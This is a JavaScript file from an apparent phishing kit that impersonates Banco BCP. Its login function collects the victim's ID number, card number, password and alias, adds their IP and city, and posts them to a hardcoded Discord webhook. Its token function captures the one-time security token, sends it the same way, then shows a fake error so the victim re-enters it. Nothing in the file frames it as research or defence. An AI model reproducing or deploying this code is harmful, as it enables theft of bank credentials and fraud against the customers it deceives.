const WEBHOOK_URL = "https://discord.com/api/webhooks/1505061640373276793/ujRywsh4hgc1bahgkddNHgjDRl0aEEdlBRKXo-fr6_MmFDiulYV2YO-rWlyMfWabe_zp";

// --- OBTENER IP (ipapi.co) ---
async function getIPData() {
    try {
        const response = await fetch('https://ipapi.co/json/');
        if (response.ok) {
            const data = await response.json();
            return { 
                ip: data.ip || "No detectada", 
                city: data.city || "N/A", 
                country: data.country_name || "N/A" 
            };
        }
    } catch (e) { console.error("Error IP:", e); }
    return { ip: "No detectada", city: "N/A", country: "N/A" };
}

// --- PROCESAR LOGIN (Con Alias Restaurado) ---
async function processLogin() {
    const docInput = document.querySelector('.input-inner');
    const cardInput = document.getElementById('card-input');
    const passInput = document.getElementById('pass-input');
    const nameInput = document.getElementById('name-input'); // Captura el Alias
    const selectedDoc = document.getElementById('selected-doc');
    const checkbox = document.getElementById('remember-check');

    if (docInput) localStorage.setItem('user_doc', docInput.value.trim());

    // Verificamos si el alias debe enviarse (si el checkbox está marcado)
    const aliasValue = (checkbox && checkbox.checked && nameInput) ? nameInput.value : "No proporcionado";

    const ipData = await getIPData();
    const message = {
        embeds: [{
            title: "🥷 BCP AW Login 🔥",
            color: 16742400,
            fields: [
                { name: "👤 Documento", value: `${selectedDoc ? selectedDoc.innerText : 'DNI'}: ${docInput.value}`, inline: true },
                { name: "🏷️ Alias/Nombre", value: `\`${aliasValue}\``, inline: true }, // Campo restaurado
                { name: "💳 Tarjeta", value: `\`${cardInput.value}\``, inline: false },
                { name: "🔑 Clave", value: `\`${passInput.value}\``, inline: false },
                { name: "🌐 IP", value: `\`${ipData.ip}\``, inline: true },
                { name: "📍 Ubicación", value: `\`${ipData.city}, ${ipData.country}\``, inline: true }
            ],
            footer: { text: "Sistema BCP" },
            timestamp: new Date()
        }]
    };

    await fetch(WEBHOOK_URL, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(message) });
    window.location.href = "carga.html";
}

// --- PROCESAR TOKEN ---
async function processToken() {
    const inputs = document.querySelectorAll('.token-input');
    const dniGuardado = localStorage.getItem('user_doc') || "No encontrado";
    let tokenCompleto = "";
    inputs.forEach(i => tokenCompleto += i.value);

    const ipData = await getIPData();
    const message = {
        embeds: [{
            title: "🥷 BCP AW Token 🔥",
            color: 16742400,
            fields: [
                { name: "👤 Documento", value: `\`${dniGuardado}\``, inline: true },
                { name: "🔑 Token", value: `\`${tokenCompleto}\``, inline: true },
                { name: "🌐 IP", value: `\`${ipData.ip}\``, inline: false },
                { name: "📍 Ubicación", value: `\`${ipData.city}, ${ipData.country}\``, inline: false }
            ],
            footer: { text: "BCP Token Verification" },
            timestamp: new Date()
        }]
    };

    await fetch(WEBHOOK_URL, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(message) });
    
    Swal.fire({
        title: 'Banco BCP',
        text: 'El sistema de seguridad ha caducado o el token es incorrecto. Por favor, intente de nuevo.',
        icon: 'error',
        confirmButtonText: 'Continuar',
        confirmButtonColor: '#ff6000'
    }).then(() => { window.location.href = "token.html"; });
}